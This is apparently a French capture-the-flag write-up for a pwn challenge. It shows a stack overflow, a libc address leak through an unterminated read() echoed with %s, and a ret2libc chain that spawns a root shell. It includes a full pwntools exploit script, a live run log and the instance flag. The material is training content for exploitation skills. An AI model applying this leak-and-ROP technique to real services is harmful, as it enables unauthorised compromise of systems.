# Le trône de l'Almamy

- **Catégorie :** Pwn
- **Points :** 400
- **Difficulté :** ⭐⭐⭐ Hard
- **Format du flag :** `GN{...}`

## Énoncé

> Almamy Samori Touré résistait avec courage face à une force supérieure. Ce binaire aussi résiste.
>
> Lancez votre instance : l'adresse et le port s'affichent ci-dessous (`nc <adresse> <port>`).
>
> **Fichiers fournis :** `almamy` (binaire), `libc.so.6` (Ubuntu 22.04)

Le binaire est un service réseau. À chaque connexion il affiche une bannière puis demande
« Votre message au guerrier : ». Le **flag est propre à l'instance** (lu dans `/flag.txt`
sur la machine distante) — il faut donc exploiter **et** récupérer le flag sur la **même
instance vivante**.

## Reconnaissance

```
$ file almamy
almamy: ELF 64-bit LSB executable, x86-64, dynamically linked, not stripped

$ checksec almamy
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found      <-- pas de canari
    NX:       NX enabled           <-- pile non exécutable
    PIE:      No PIE (0x400000)     <-- adresses fixes
```

Binaire **non strippé** : les symboles `main`, `vuln`, etc. sont visibles.

### La vulnérabilité

Fonction `vuln()` (`0x4011fd`) :

```c
char buf[0x60];              // buf = rbp-0x60 (96 octets)
read(0, buf, 0x190);         // lit jusqu'à 0x190 octets  --> débordement
printf("Almamy répond : %s\n", buf);   // ré-affiche le buffer en %s
```

- **Buffer overflow de pile** classique : on lit 0x190 octets dans un buffer de 0x60.
- **Offset jusqu'à RIP sauvegardé = 0x68** (`0x60` buffer + `0x8` RBP sauvegardé).
- **Pas de canari** → le débordement vers RIP est direct.

### La « résistance » (pourquoi c'est Hard)

Le binaire ne contient **aucun gadget ROP utile** : pas de `pop rdi`, `pop rsi`, `pop rdx`,
`pop rax`, ni `syscall`. Uniquement `ret`, `pop rbp ; ret`, `leave ; ret`. Impossible
d'obtenir un shell avec les seuls gadgets du binaire → **un leak de la libc est obligatoire**,
puis un ret2libc utilisant les gadgets de la libc elle-même.

**Decoy :** la chaîne `GN{f4ux_r3sp0ns3_l3ur3_p4s_l1bc}` (à `0x402008`) est affichée comme
modèle de réponse. Elle contient explicitement « leurre pas libc » — **ce n'est PAS le flag**.

## Primitive de leak (le cœur de l'exploit)

`read()` **ne termine pas la chaîne par un octet nul**. Or, juste après le buffer
(`buf+8`), la pile non initialisée contient une **adresse libc résiduelle** : l'adresse de
retour laissée par le `puts()` de la bannière (l'instruction juste après
`call _IO_do_write` dans `_IO_file_overflow`). En envoyant **exactement 8 octets**, le
`printf("... %s", buf)` déborde sur ce résidu et **fuit 6 octets de la libc**.

Problème : on ne peut **pas** leaker ET déborder dans un même `read()` (l'écriture
contiguë détruit le résidu). Solution : **reboucler RIP vers `main()`** pour que son
`puts()` de bannière **régénère** le résidu sur la frame `vuln()` suivante.

### Le piège d'alignement (local 2.43 vs distant 2.35)

En local (glibc 2.43) la boucle vers `main()` fonctionnait directement. Sur l'hôte
distant (**glibc 2.35**), reboucler sur `main()` faisait **crasher** le programme sur une
instruction `movaps` du `printf` du prompt : `rsp` tombait sur la mauvaise parité 16 octets.

**Correctif :** insérer un gadget `ret` (`0x40101a`) **avant chaque** `main` pour rétablir
l'alignement :

```
pay1 = b'A'*0x60 + p64(0x404900) + p64(RET) + p64(MAIN) + p64(RET) + p64(MAIN)
```

- `0x404900` = faux RBP (zone writable) pour les `leave ; ret`.
- Après ce correctif : 3 `read()` consécutifs OK (loop / leak / exploit).

## Chaîne complète (une seule connexion, 3 lectures)

1. **read#1** — débordement, rebouclage aligné vers `main` (régénère la bannière `puts()`
   + deux nouvelles lectures `vuln`).
2. **read#2** — envoi de 8 octets → l'écho `%s` recrache le résidu `_IO_file_overflow+0x103`
   → base de la libc.
3. **read#3** — ret2libc : `ret` (alignement) ; `pop rdi ; "/bin/sh"` ; `system` → **shell root**.

### Offset de leak spécifique à la version

- Libc distante = **2.35 (Ubuntu 2.35-0ubuntu3.18)** : le `call _IO_do_write` fait 5 octets
  à `0x8cdde` → adresse de retour = **`0x8cde3`** (`_IO_file_overflow+0x103`).
- Contrôle de cohérence : les 12 bits de poids faible du leak doivent valoir `0xde3` et la
  base libc doit être alignée sur une page (`& 0xfff == 0`).

## Exécution réelle (instance live)

```
$ python3 -I exploit.py remote 2.29.171.15 35738
[+] Opening connection to 2.29.171.15 on port 35738: Done
[+] leak      = 0x74c38a807de3        # 12 bits bas = 0xde3  (conforme)
[+] libc base = 0x74c38a77b000        # page-alignée  (assert OK)
=====SHELL OUTPUT=====
---
uid=0(root) gid=0(root) groups=0(root)
GN{67f52483905a9c10018d9b8a677ab5df}
PWNED_OK
[FLAG 12] GN{67f52483905a9c10018d9b8a677ab5df} => correct: Correct
```

### Flag

```
GN{67f52483905a9c10018d9b8a677ab5df}
```

*(Valeur propre à cette instance — le `/flag.txt` change à chaque spawn. Exploiter et
soumettre impérativement sur la même instance vivante.)*

## Exploit (`exploit.py`)

```python
#!/usr/bin/env python3
# ARPT CTF [12] "Le trone de l'Almamy" - Pwn Hard
import sys
from pwn import *

context.binary = exe = ELF('./almamy', checksec=False)
context.log_level = 'info'

MAIN  = 0x401267
VULN  = 0x4011fd
RET   = 0x40101a   # gadget ret, aligne les ré-entrées dans main (movaps glibc 2.35)

if len(sys.argv) >= 3 and sys.argv[1] == 'remote':
    HOST, PORT = sys.argv[2], int(sys.argv[3])
    libc = ELF('./libc.so.6', checksec=False)
    LEAK_OFF = 0x8cde3            # _IO_file_overflow+0x103 (glibc 2.35 fournie)
    io = remote(HOST, PORT)
else:
    libc = ELF('/usr/lib/x86_64-linux-gnu/libc.so.6', checksec=False)
    LEAK_OFF = libc.symbols['_IO_file_overflow'] + 0x100
    io = exe.process()

# iter#1 : debordement, boucle main -> main (alignee)
pay1 = b'A'*0x60 + p64(0x404900) + p64(RET) + p64(MAIN) + p64(RET) + p64(MAIN)
io.recvuntil(b'guerrier : ')
io.send(pay1)

# iter#2 : 8 octets -> leak de l'adresse libc residuelle via %s
io.recvuntil(b'guerrier : ')
io.send(b'B'*8)
data = io.recvuntil(b'guerrier : ')
seg = data[data.find(b'Almamy r'):]
after = seg.split(b'B'*8, 1)[1]
leak = u64(after.split(b'\n')[0][:6].ljust(8, b'\x00'))
libc.address = leak - LEAK_OFF
log.success('leak      = %#x', leak)
log.success('libc base = %#x', libc.address)
assert libc.address & 0xfff == 0, 'base libc non alignee -> mauvais LEAK_OFF'

# iter#3 : ret2libc system("/bin/sh")
rop = ROP(libc)
POP_RDI = rop.find_gadget(['pop rdi', 'ret'])[0]
RET     = rop.find_gadget(['ret'])[0]
binsh   = next(libc.search(b'/bin/sh\x00'))
system  = libc.symbols['system']

chain  = b'A'*0x60 + p64(0x404900)
chain += p64(RET)                      # alignement 16 octets (movaps dans system)
chain += p64(POP_RDI) + p64(binsh)
chain += p64(system)
io.send(chain)

io.recvline()
io.sendline(b'id; cat flag* /flag* 2>/dev/null; echo PWNED_OK')
io.interactive()
```

## Leçons

1. **`read()` sans null-byte + `%s`** = primitive de leak gratuite sur la pile non
   initialisée. Le résidu d'un `puts()`/`printf` antérieur donne directement une adresse libc.
2. **Reboucler sur `main`** permet de séparer leak et exploitation quand on ne peut pas
   faire les deux dans une seule lecture — et régénère au passage les résidus utiles.
3. **Alignement de pile 16 octets** : glibc récente (`movaps`) crashe sur `rsp` mal aligné.
   Ajouter un gadget `ret` avant un appel de fonction ou une ré-entrée résout le fault.
4. **Flag per-instance** : exploiter et soumettre sur la **même** instance vivante — ne
   jamais re-spawn entre les deux (sinon flag invalide).
5. **Decoy** : ne jamais soumettre une chaîne `GN{...}` trouvée en clair dans le binaire
   (`GN{f4ux_r3sp0ns3_l3ur3_p4s_l1bc}`) ; le vrai flag vient du shell.

---

*ARPT Cyber Challenge 2026 — Katagiri*
